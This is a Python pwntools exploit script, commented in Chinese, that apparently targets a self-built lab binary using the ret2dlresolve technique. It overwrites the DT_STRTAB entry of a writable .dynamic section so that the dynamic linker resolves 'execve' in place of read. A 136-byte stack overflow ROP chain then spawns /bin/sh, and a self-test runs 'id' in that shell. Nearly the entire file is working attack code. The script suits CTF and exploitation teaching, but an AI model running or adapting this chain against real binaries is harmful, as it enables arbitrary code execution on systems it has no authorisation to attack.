#!/usr/bin/env python3
"""高级选题 ret2dlresolve 利用脚本（自建 64 位靶场 lab/dlresolve_lab）。

原理（对应 CTF-Wiki ret2dlresolve「思路 2 — 修改 .dynamic」）:
    ELF 的 No RELRO 情况下 .dynamic 段可写。动态链接器在解析 PLT 符号时，
    通过 link_map->l_info[DT_STRTAB] 找到 .dynamic 中的字符串表条目，再取
    其 d_un.d_ptr 作为字符串表地址，配合重定位项里的 st_name 拼出符号名。
    我们只需把 DT_STRTAB 改成 (伪造字符串表 - st_name)，就能让链接器按
    我们写的名字去解析符号。

    这里把 read 的名字改成 "execve"，然后触发 read 的 PLT 重定位：
    链接器会把 "execve" 解析出来（libc 中真实存在，但本程序从未导入），
    并把它当作 read 的解析结果调用，寄存器已由 pop3 gadget 布置为
    execve("/bin/sh", NULL, NULL)。

    整个利用不需要泄露 libc：链接器使用真实 link_map 的 scope，按名字
    在 libc 中查找到 execve。

靶场原语:
    1) read(0, stage, 0x200)   填充 .bss 中的 stage（放伪造字符串）
    2) read(0, &dst, 8)        给出目标地址
    3) read(0, dst, 8)         向该地址写 8 字节（改 DT_STRTAB.d_un）
    4) read(0, buf, 0x200)     栈溢出（buf -> ret 偏移 136）
"""
import os
import struct
import sys

from pwn import *

context.arch = 'amd64'
context.log_level = 'info'

BINARY = './lab/dlresolve_lab'
OFFSET = 136

elf = ELF(BINARY, checksec=False)

STAGE    = elf.symbols['stage']
POP3     = elf.symbols['gadget_pop3']          # pop rdi; pop rsi; pop rdx; ret
PLT0     = elf.get_section_by_name('.plt').header.sh_addr
STAGE_SH = STAGE + 0x10                        # "/bin/sh" 在 stage 中的位置


def _find_symbol(name):
    """在 .dynsym 中找导入符号（st_shndx == SHN_UNDEF）的 st_name。"""
    dynsym = elf.get_section_by_name('.dynsym').header.sh_addr
    dynstr = elf.get_section_by_name('.dynstr').header.sh_addr
    for i in range(elf.get_section_by_name('.dynsym').header.sh_size // 24):
        st_name, _, _, st_shndx, _, _ = struct.unpack('<IBBHQQ', elf.read(dynsym + i * 24, 24))
        if st_name and st_shndx == 0:
            if elf.read(dynstr + st_name, 32).split(b'\x00')[0] == name:
                return st_name
    raise RuntimeError(f'symbol {name!r} not found')


def _reloc_index(sym):
    """符号在 .rela.plt 中的下标（即 PLT stub 里 push 的立即数）。"""
    rela = elf.get_section_by_name('.rela.plt')
    got = elf.got[sym]
    for i in range(rela.header.sh_size // 24):
        r_offset, _, _ = struct.unpack('<QQq', elf.read(rela.header.sh_addr + i * 24, 24))
        if r_offset == got:
            return i
    raise RuntimeError(f'reloc for {sym!r} not found')


def _dt_strtab_dun():
    """返回 .dynamic 中 DT_STRTAB 条目的 d_un 地址（可写时用于篡改）。"""
    dyn = elf.get_section_by_name('.dynamic')
    for i in range(0, dyn.header.sh_size, 16):
        tag, _ = struct.unpack('<QQ', elf.read(dyn.header.sh_addr + i, 16))
        if tag == 5:                       # DT_STRTAB
            return dyn.header.sh_addr + i + 8
    raise RuntimeError('DT_STRTAB not found')


ST_NAME_READ = _find_symbol(b'read')
READ_IDX     = _reloc_index('read')
DT_STRTAB_DUN = _dt_strtab_dun()

log.info(f'stage           = {STAGE:#x}')
log.info(f'pop rdi/rsi/rdx = {POP3:#x}')
log.info(f'plt0            = {PLT0:#x}')
log.info(f'read: st_name   = {ST_NAME_READ:#x}, reloc idx = {READ_IDX}')
log.info(f'DT_STRTAB.d_un  = {DT_STRTAB_DUN:#x}')


def build(name: bytes = b'execve', param: bytes = b'/bin/sh') -> bytes:
    """生成 1040 字节输入：stage(0x200) + &dst(8) + 新 DT_STRTAB(8) + 溢出链(0x200)。"""
    stage = (name + b'\x00').ljust(0x10, b'\x00') + (param + b'\x00')
    stage = stage.ljust(0x200, b'\x00')     # 必须补足 0x200，否则后续 read 错位

    fake_strtab = STAGE - ST_NAME_READ      # 使 strtab + st_name == stage（即 name）

    chain  = b'A' * OFFSET
    chain += p64(POP3) + p64(STAGE + 0x10) + p64(0) + p64(0)
    chain += p64(PLT0) + p64(READ_IDX)      # 触发 _dl_runtime_resolve

    return stage + p64(DT_STRTAB_DUN) + p64(fake_strtab) + chain.ljust(0x200, b'B')


def exploit(p):
    p.recvuntil(b'welcome to dlresolve lab')
    p.send(build())
    return p


def main():
    p = process(BINARY)
    exploit(p)
    p.interactive()


def selftest():
    """非交互自检：证明链接器解析出 execve 并执行了 shell 命令。"""
    p = process(BINARY)
    exploit(p)
    p.send(b'echo SHELL_OK; id; exit\n')
    out = p.recvrepeat(3)
    sys.stdout.write(out.decode('latin-1'))
    ok = b'SHELL_OK' in out
    print('[selftest]', 'PASS' if ok else 'FAIL')
    return 0 if ok else 1


if __name__ == '__main__':
    if '--selftest' in sys.argv:
        sys.exit(selftest())
    main()
